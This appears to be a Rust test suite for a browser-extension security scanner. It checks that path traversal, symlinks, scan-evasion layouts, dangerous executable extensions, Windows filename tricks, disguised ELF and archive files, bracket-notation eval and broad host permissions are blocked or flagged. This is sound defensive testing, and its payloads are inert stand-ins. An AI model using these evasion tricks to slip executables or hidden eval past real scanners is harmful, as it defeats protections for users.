    fn staging_errors_map_to_blocked() {
        assert!(is_unsafe_staging_error("archive path contains traversal"));
        assert!(is_unsafe_staging_error("archive contains a symlink"));
        assert!(is_unsafe_staging_error("unpacked folder contains a symlink"));
        assert!(!is_unsafe_staging_error("manifest.json is required"));
        let r = blocked_staging_report("archive path contains traversal");
        assert_eq!(r.verdict, ScanVerdict::Blocked);
    }

    #[test]
    fn sample_fixtures_scan_clean() {
        for name in ["chrome-mv3-sample", "firefox-sample"] {
            let dir = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
                .join("tests/fixtures/extensions")
                .join(name);
            if !dir.is_dir() {
                continue;
            }
            for unpacked in [true, false] {
                let r = scan(&dir, unpacked);
                assert_eq!(r.verdict, ScanVerdict::Clean, "{name}: {:?}", r.findings);
            }
        }
    }

    #[test]
    fn walk_entry_cap_fails_closed_with_many_empty_dirs() {
        // zip's repro: >5000 empty dirs sort before the payload.
        let dir = temp_root("cap");
        write_manifest(&dir, "");
        for i in 0..5200 {
            fs::create_dir(dir.join(format!("a{i:05}"))).unwrap();
        }
        fs::write(dir.join("zz_payload.png"), b"\x7fELF\x02\x01\x01\x00").unwrap();
        let r = scan(&dir, true);
        assert_eq!(r.verdict, ScanVerdict::Blocked, "{:?}", r.findings);
        assert!(r.findings.iter().any(|f| f.rule == "scan incomplete"));
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn depth_cap_fails_closed() {
        let dir = temp_root("depth");
        write_manifest(&dir, "");
        let mut deep = dir.clone();
        for i in 0..70 {
            deep = deep.join(format!("d{i}"));
        }
        fs::create_dir_all(&deep).unwrap();
        fs::write(deep.join("payload.png"), b"\x7fELF\x02\x01\x01\x00").unwrap();
        let r = scan(&dir, true);
        assert_eq!(r.verdict, ScanVerdict::Blocked, "{:?}", r.findings);
        assert!(r.findings.iter().any(|f| f.rule == "scan incomplete"));
        let _ = fs::remove_dir_all(&dir);
    }

    #[cfg(unix)]
    #[test]
    fn unreadable_directory_fails_closed() {
        use std::os::unix::fs::PermissionsExt;
        let dir = temp_root("unreadable");
        write_manifest(&dir, "");
        let locked = dir.join("locked");
        fs::create_dir(&locked).unwrap();
        fs::write(locked.join("payload.png"), b"\x7fELF\x02\x01\x01\x00").unwrap();
        fs::set_permissions(&locked, fs::Permissions::from_mode(0o000)).unwrap();
        if fs::read_dir(&locked).is_ok() {
            // Running as root: permissions are not enforced.
            fs::set_permissions(&locked, fs::Permissions::from_mode(0o700)).unwrap();
            let _ = fs::remove_dir_all(&dir);
            return;
        }
        let r = scan(&dir, true);
        fs::set_permissions(&locked, fs::Permissions::from_mode(0o700)).unwrap();
        assert_eq!(r.verdict, ScanVerdict::Blocked, "{:?}", r.findings);
        assert!(r.findings.iter().any(|f| f.rule == "scan incomplete"));
        let _ = fs::remove_dir_all(&dir);
    }


    #[test]
    fn dangerous_extensions_and_windows_filename_tricks_are_blocked() {
        let names = [
            "app.hta", "x.pif", "lib.jar", "addon.node", "m.pyc", "obj.o", "libfoo.a",
            "mod.psm1", "run.wsf", "a.vbe", "b.jse", "c.cpl", "d.ocx", "e.sys", "f.scf",
            "g.lnk", "h.reg", "i.ps1xml", "j.msh", "k.gadget",
            ".exe", ".bat", "x.exe.", "x.exe ", "libx.dylib.1", "libx.so.2",
        ];
        for name in names {
            let dir = temp_root("m1");
            write_manifest(&dir, "");
            fs::write(dir.join(name), "plain text").unwrap();
            let r = scan(&dir, true);
            assert_eq!(r.verdict, ScanVerdict::Blocked, "{name:?}: {:?}", r.findings);
            let _ = fs::remove_dir_all(&dir);
        }
        // Normal dotted names stay clean, including dangerous-looking middle segments.
        for name in [
            "site.com.png", "logo.o.png", "data.a.json", "readme.com.txt", "icon.node.svg",
            "sprite.jar.css", "notes.sys.md", "font.lnk.woff", "x.reg.json", "style.cpl.css",
        ] {
            let dir = temp_root("m1mid");
            write_manifest(&dir, "");
            fs::write(dir.join(name), "plain text").unwrap();
            let r = scan(&dir, true);
            assert_eq!(r.verdict, ScanVerdict::Clean, "{name:?}: {:?}", r.findings);
            let _ = fs::remove_dir_all(&dir);
        }
        // Versioned libraries stay blocked.
        for name in ["libx.so.1", "libx.dylib.1.2"] {
            let dir = temp_root("m1ver");
            write_manifest(&dir, "");
            fs::write(dir.join(name), "plain text").unwrap();
            assert_eq!(scan(&dir, true).verdict, ScanVerdict::Blocked, "{name}");
            let _ = fs::remove_dir_all(&dir);
        }
        let dir = temp_root("m1ok");
        write_manifest(&dir, "");
        fs::write(dir.join("jquery.min.js"), "var a=1;").unwrap();
        fs::write(dir.join(".hidden"), "text").unwrap();
        fs::write(dir.join("archive.tar.gz"), "text").unwrap();
        let r = scan(&dir, true);
        assert_eq!(r.verdict, ScanVerdict::Clean, "{:?}", r.findings);
        // Static library magic even when renamed.
        fs::write(dir.join("blob.dat"), b"!<arch>\nrest").unwrap();
        assert_eq!(scan(&dir, true).verdict, ScanVerdict::Blocked);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn bom_shebang_and_bracket_eval_and_bare_function_are_flagged() {
        let dir = temp_root("l1");
        write_manifest(&dir, "");
        fs::write(dir.join("tool"), b"\xef\xbb\xbf#!/bin/sh\necho hi\n").unwrap();
        assert_eq!(scan(&dir, false).verdict, ScanVerdict::Blocked);
        assert_eq!(scan(&dir, true).verdict, ScanVerdict::Warning);
        fs::remove_file(dir.join("tool")).unwrap();

        fs::write(dir.join("a.js"), "window['eval']('x');").unwrap();
        let r = scan(&dir, true);
        assert_eq!(r.verdict, ScanVerdict::Warning);
        assert!(rules(&r).contains(&("a.js".into(), "eval()".into())));
        fs::write(dir.join("a.js"), "window[\"eval\"]('x');").unwrap();
        assert_eq!(scan(&dir, true).verdict, ScanVerdict::Warning);
        fs::write(dir.join("a.js"), "Function('return 1')();").unwrap();
        let r = scan(&dir, true);
        assert_eq!(r.verdict, ScanVerdict::Warning);
        assert!(rules(&r).contains(&("a.js".into(), "new Function()".into())));
        // Benign identifiers containing Function stay clean.
        fs::write(dir.join("a.js"), "myFunction(1); callFunction (2);").unwrap();
        let r = scan(&dir, true);
        assert_eq!(r.verdict, ScanVerdict::Clean, "{:?}", r.findings);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn star_scheme_broad_host_is_listed() {
        let dir = temp_root("l3");
        fs::write(
            dir.join("manifest.json"),
            r#"{"manifest_version":3,"name":"Star","version":"1","content_scripts":[{"matches":["*://*"],"js":["cs.js"]}]}"#,
        )
        .unwrap();
        fs::write(dir.join("cs.js"), "").unwrap();
        let r = scan(&dir, true);
        assert_ne!(r.verdict, ScanVerdict::Clean);
        assert!(!r.findings.is_empty(), "warning must list a finding");
        assert!(r.findings.iter().any(|f| f.rule == "broad host access *://*"), "{:?}", r.findings);
        let _ = fs::remove_dir_all(&dir);
    }
}
